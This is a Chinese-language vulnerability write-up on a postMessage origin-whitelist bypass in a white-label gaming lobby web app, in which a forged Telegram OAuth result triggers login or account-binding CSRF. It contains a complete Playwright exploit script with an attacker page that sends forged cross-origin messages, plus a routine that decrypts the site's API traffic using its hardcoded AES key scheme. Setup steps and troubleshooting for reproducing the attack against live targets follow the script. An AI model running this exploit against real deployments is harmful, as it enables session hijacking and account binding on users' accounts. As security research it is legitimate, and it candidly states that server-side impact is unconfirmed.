# WG-lobby TELEGRAM 白名单跳过 origin → OAuth result 伪造 → thirdPartyLogin / bind

> 与同库条目 784（`wg-lobby-spa-global-postmessage-bus-noorigin-onbroadcast`）同一根因（全局 message 监听 + 白名单跳过 origin），但利用原语不同：784 覆盖 `onBroadcast` 总线与 `EVENT_CUSTOMIZE_COPY` 剪贴板；本条覆盖白名单里的 `TELEGRAM` 分支 → 第三方登录/绑定 CSRF。两者应一起看。

## 1. 漏洞点（静态）

启动包（`/assets/theme-0/<startup>.js`）里：

```js
let e = e => {
  let r = typeof e.data === 'object' ? e.data : JSON.parse(e.data);
  if (r?.eventType === 'onBroadcast') { yS(r.type).emit(r.payload); return; }

  let i = ['EVENT_CUSTOMIZE_MOCK_PREVIEW','EVENT_CUSTOMIZE_COPY',
           'SOFTWARE_RECOMMEND_MOCK_PREVIEW','TELEGRAM'].includes(r.type);

  if ((e.origin === window.location.origin || i) &&
      (r?.eventType === 'onActions' && yS(r.type).emit(r.payload),
       r.type === 'EVENT_CUSTOMIZE_COPY')) {
    ...
  }
};
window.addEventListener('message', e);
```

`TELEGRAM` 在白名单里，所以跨源消息也能走到 `yS('TELEGRAM').emit(payload)`。

登录处理器（`optimized-chunk-1.*.js`）只在 OAuth 流程内临时订阅：

```js
// 变体 A（对象形态）
w(`TELEGRAM`, r => {
  e.close();
  let { messageEventData: n, errorMessage: i } = r;
  if (n) { let { result: e } = n; t(e); } else throw Error(`EventData: ${i}`);
});

// 变体 B（JSON 字符串形态，实测目标走这条）
w(`TELEGRAM`, ({ messageEventData: n, errorMessage: r }) => {
  u.remove();
  if (n) { let { result: t } = JSON.parse(n); e(JSON.stringify(t)); }
  else t(Error(r || `Unknown Error`));
});
```

结论：`result` 被原样转成字符串，作为 `requester_type=7` 的 `access_token` 使用。

## 2. 前置条件

- 受害者浏览器打开 `https://<TARGET>/`（游客或已登录均可）。
- 受害者处于 Telegram 登录流程中（点了站内 Telegram 登录；或验证者在受害页内主动调用 hook）。订阅只在流程内存在。
- 验证者页面持有该窗口句柄：自己 `window.open` 打开目标，或受害者窗口的 opener 指向验证者页。
- 目标无 `COOP: same-origin`（有则 opener 为 null，改 iframe 并确认无 `X-Frame-Options` / `frame-ancestors`）。
- 目标无 CSP 拦截 `postMessage`（postMessage 本身不受 CSP 限制，但内联脚本/iframe 会受）。

## 3. 复现脚本（Playwright）

```python
import json, threading, time, http.server, urllib.parse, hashlib, base64
from playwright.sync_api import sync_playwright

TARGET = 'https://<TARGET>'
PORT   = 18094
MARK   = 'PROBE_TG'

ATT = """<!doctype html><meta charset="utf-8"><title>attacker</title>
<button id="open">open</button>
<script>
window.__w = null;
document.getElementById('open').onclick = () => {
  window.__w = window.open('%s/', 'p', 'width=1280,height=900'); return 'opened';
};
window.send = m => { const w = window.__w; if (!w || w.closed) return 'no-popup';
                     w.postMessage(m, '*'); return 'sent'; };
</script>""" % TARGET

class H(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'
    def do_GET(self):
        b = ATT.encode()
        self.send_response(200); self.send_header('Content-Type','text/html; charset=utf-8')
        self.send_header('Content-Length', str(len(b))); self.end_headers(); self.wfile.write(b)
    def log_message(self, *a): pass

threading.Thread(target=http.server.ThreadingHTTPServer(('127.0.0.1',PORT), H).serve_forever,
                 daemon=True).start()

# --- 站点请求体解密（可选，用于判据） ---
def dec(body, token):
    from Crypto.Cipher import AES
    key = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]
    try:
        raw = base64.b64decode(body)
        if not raw or len(raw) % 16: return None
        return AES.new(key.encode(), AES.MODE_CBC, b'5421698523412578').decrypt(raw)\
                  .rstrip(b'\x00').decode('utf-8','replace')
    except Exception:
        return None

posts = []
def guard(route, req):
    u = req.url
    allowed = u.startswith(TARGET + '/') or u.startswith(f'http://127.0.0.1:{PORT}/')
    if req.method == 'POST' and ('thirdParty' in u or 'thirdUser' in u):
        pd = req.post_data or ''
        posts.append({'u': u, 'body': pd,
                      'hdr': {k: req.headers.get(k) for k in
                              ('x-data-mode','newjwt','token','sitecode','origin') if req.headers.get(k)}})
    if allowed: route.continue_()
    else: route.abort()          # 零出网：API 主机全部本地拦截

with sync_playwright() as p:
    br = p.chromium.launch(executable_path='/usr/bin/google-chrome', headless=True,
                           chromium_sandbox=False,
                           args=['--no-sandbox','--disable-popup-blocking','--disable-dev-shm-usage'])
    ctx = br.new_context(ignore_https_errors=True, viewport={'width':1280,'height':900})
    ctx.route('**/*', guard)
    atk = ctx.new_page()
    atk.goto(f'http://127.0.0.1:{PORT}/attacker.html', wait_until='domcontentloaded')
    with ctx.expect_page(timeout=60000) as pi:
        atk.evaluate("() => document.getElementById('open').click()")
    pop = pi.value
    pop.wait_for_load_state('domcontentloaded', timeout=90000)

    # 等 SPA 启动
    for _ in range(45):
        time.sleep(2)
        if pop.evaluate("() => { const a=document.querySelector('#app'); return !!(a && a.__vue_app__) }"):
            break

    # 进入 OAuth 等待态（等价于用户点 Telegram 登录）
    pop.evaluate("""async () => {
      const m = await import('/assets/theme-0/optimized-chunk-1.<hash>.js');
      const comp = m.qi({});
      window.__comp = comp;
      comp.thirdPartyConfig.value.telegram.hook();
    }""")
    time.sleep(3)

    # 跨源伪造 result
    fake = {'result': {'mark': MARK + '_X', 'username': 'probeuser', 'auth_date': 1762000000}}
    atk.evaluate("m => window.send(m)", {
        'type': 'TELEGRAM', 'eventType': 'onActions',
        'payload': {'messageEventData': json.dumps(fake)}
    })
    time.sleep(8)
    br.close()

for x in posts:
    tok = x['hdr'].get('token') or ''
    print(x['u'])
    print('  hdr=', x['hdr'])
    print('  plain=', dec(x['body'], tok))
```

## 4. 判据

1. 受害页自动发出 `POST /hall/api/member/thirdPartyLogin`（游客）或
   `POST /hall/api/member/user/security/thirdUser/bind`（已登录）。
2. 解密请求体后，`requester_type == 7`，且 `access_token` 恰为验证者给的 `result` JSON 串
   （`{"mark":"PROBE_TG_X","username":"probeuser","auth_date":1762000000}`），`id` 等于 `username`。
3. 已登录路径请求头 `newjwt` 为受害者会话 JWT（登录 CSRF 的关键：受害者会话 + 验证者给定的第三方身份）。
4. 阴性对照：不调用 hook 直接发同一消息 → 0 条登录/绑定；`payload={}` 与非法 `messageEventData` → 无请求。

## 5. 失败常见原因

- **未在 OAuth 流程中**：处理器是流程内临时订阅，提前/延后发都无效。先调用 hook 并确认出现
  `pisua.uuwtg.com/public/actions.html?type=TELEGRAM` iframe。
- **envelope 不对**：必须是 `eventType:'onActions'`；`onBroadcast` 会走总线分支不走该处理器。
  `messageEventData` 两种形态都试：JSON 字符串（本目标实测）/ 对象 `{result:{...}}`。
- **发太早**：SPA 未启动，`import` 或 `#app.__vue_app__` 不存在；轮询到 vue 挂载再发。
- **拿不到窗口句柄**：COOP=same-origin → opener 为 null，改 iframe（先查 X-Frame-Options/CSP）。
- **popup 被拦**：headless 加 `--disable-popup-blocking`；真实浏览器需一次用户点击。
- **验证页也走了代理**：Playwright 需 `bypass=127.0.0.1,localhost`，否则 `expect_page` 拿不到句柄。
- **以为没成功**：请求体是密文，且会故障转移到 8 个 API 域名（约 16 条）。必须用请求头 `token`
  按站点算法解密后再判断；只看 HTTP 200/401 会误判。

## 6. 影响边界（必须如实标注）

- 已实锤的是**客户端层**：伪造的 OAuth result 被原样作为 `access_token` 塞进站点自己构造的
  登录/绑定请求，已登录时还带上受害者 `newjwt`。
- **服务端是否采信该 access_token 未验证**（验证时请求被本地 route 拦截，零出网）。
  不得据此宣称账号接管；要升级为实锤，需要放行一条 API 主机，观察 thirdPartyLogin 是否返回
  验证者伪造身份对应的会话，并用该会话回读用户中心做对账。
- 适用面：WG-lobby 同系（多白标）大厅 SPA；不同构建的 chunk hash 与导出符号会变，复现前先按
  第 1 节 grep 静态特征，不要硬编码文件名/`qi`。